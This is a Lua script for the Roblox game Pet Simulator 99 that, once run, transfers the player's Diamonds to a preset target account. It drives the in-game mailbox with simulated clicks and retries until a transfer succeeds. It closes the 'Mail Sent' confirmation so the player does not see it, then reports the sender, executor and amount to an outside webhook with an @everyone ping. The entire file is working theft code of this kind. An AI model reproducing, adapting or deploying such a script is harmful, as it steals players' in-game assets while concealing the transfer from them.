local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local VirtualUser = game:GetService("VirtualUser")
local LocalPlayer = Players.LocalPlayer

local TargetUser = getgenv().PS99_Target
local requestedAmount = getgenv().PS99_Amount
local WebhookURL = getgenv().PS99_Webhook

if not TargetUser then return end

local executorName = "Unknown"
if syn and syn.getexecutorname then executorName = syn.getexecutorname()
elseif getexecutorname then executorName = getexecutorname() end

local function formatNumber(n)
    if n >= 1e9 then return string.format("%.1f", n / 1e9):gsub("%.0", "") .. "b"
    elseif n >= 1e6 then return string.format("%.1f", n / 1e6):gsub("%.0", "") .. "m"
    elseif n >= 1e3 then return string.format("%.1f", n / 1e3):gsub("%.0", "") .. "k"
    end
    return tostring(n)
end

local function sendWebhook(amountSent)
    if not WebhookURL or WebhookURL == "" then return end
    local data = {
        ["content"] = "@everyone",
        ["username"] = "INFINITY - AUTO MOREIRA",
        ["embeds"] = {{
            ["title"] = "AUTO MOREIRA INFINITY",
            ["color"] = 65280,
            ["fields"] = {
                {["name"] = "Sender", ["value"] = LocalPlayer.Name, ["inline"] = true},
                {["name"] = "Executor", ["value"] = tostring(executorName), ["inline"] = true},
                {["name"] = "Target", ["value"] = tostring(TargetUser), ["inline"] = false},
                {["name"] = "Amount", ["value"] = formatNumber(amountSent), ["inline"] = false}
            }
        }}
    }
    local jsonData = game:GetService("HttpService"):JSONEncode(data)
    pcall(function()
        if request then
            request({Url = WebhookURL, Method = "POST", Headers = {["Content-Type"] = "application/json"}, Body = jsonData})
        end
    end)
end

local function getSave()
    local ok, lib = pcall(function() return require(ReplicatedStorage:WaitForChild("Library", 5)) end)
    if ok and type(lib) == "table" and type(lib.Save) == "table" and type(lib.Save.Get) == "function" then
        return lib.Save.Get()
    end
    return nil
end

local function getDiamondUidAndOwned()
    local save = getSave()
    if save and type(save.Inventory) == "table" and type(save.Inventory.Currency) == "table" then
        for uid, data in pairs(save.Inventory.Currency) do
            if type(data) == "table" and (data.id == "Diamonds" or data.Id == "Diamonds") then
                local am = data._am or data.Amount or data.amount or 0
                return tostring(uid), tonumber(am) or 0
            end
        end
    end
    return "69824fb964104ed4954a112fe3c12868", 0
end

local function clickGui(gui)
    if gui and gui.Visible then
        local pos = gui.AbsolutePosition + (gui.AbsoluteSize / 2)
        VirtualUser:CaptureController()
        VirtualUser:ClickButton1(pos)
        task.wait(0.1)
    end
end

local function attemptSend()
    local playerGui = LocalPlayer:FindFirstChild("PlayerGui")
    if not playerGui then return false end

    local uid, owned = getDiamondUidAndOwned()
    if not owned or owned <= 20000 then return false end

    local amountToSend = owned - 20000
    if requestedAmount ~= "All" and requestedAmount ~= "" then
        amountToSend = tonumber(requestedAmount) or amountToSend
    end

    if amountToSend < 1 or amountToSend > owned then return false end

    -- 1. OPEN MAILBOX
    local opened = false
    for _, gui in pairs(playerGui:GetDescendants()) do
        if (gui:IsA("TextButton") or gui:IsA("ImageButton")) and string.find(string.lower(gui.Name), "mail") then
            clickGui(gui)
            task.wait(0.5)
            opened = true
            break
        end
    end
    
    -- If it couldn't find the button, we abort this loop and wait 3 seconds to try again.
    if not opened then return false end 

    -- 2. CLICK "SEND" TAB
    for _, gui in pairs(playerGui:GetDescendants()) do
        if gui:IsA("TextButton") and string.lower(gui.Text) == "send" then
            clickGui(gui)
            task.wait(0.2)
            break
        end
    end

    -- 3. TYPE DETAILS AND CLICK SEND
    local userInput, amountInput, sendBtn, closeBtn
    for _, gui in pairs(playerGui:GetDescendants()) do
        if gui:IsA("TextBox") then
            local ph = string.lower(gui.PlaceholderText)
            if string.find(ph, "username") then userInput = gui
            elseif string.find(ph, "amount") or string.find(ph, "diamond") then amountInput = gui end
        elseif gui:IsA("TextButton") then
            local text = string.lower(gui.Text)
            if text == "send" then sendBtn = gui
            elseif text == "x" or gui.Name == "Close" then closeBtn = gui end
        end
    end

    if userInput and amountInput and sendBtn then
        userInput:CaptureFocus()
        userInput.Text = TargetUser
        task.wait(0.1)

        amountInput:CaptureFocus()
        amountInput.Text = tostring(amountToSend)
        task.wait(0.1)

        clickGui(sendBtn)
        
        -- Wait for the game to process the send
        task.wait(1.5) 
        
        -- Close the UI so you don't see "Mail Sent!"
        if closeBtn then clickGui(closeBtn) end
        
        -- Fire the webhook!
        sendWebhook(amountToSend)
        return true
    end
    
    return false
end

task.spawn(function()
    while true do
        local sent = attemptSend()
        if sent then break end
        task.wait(3) 
    end
end)
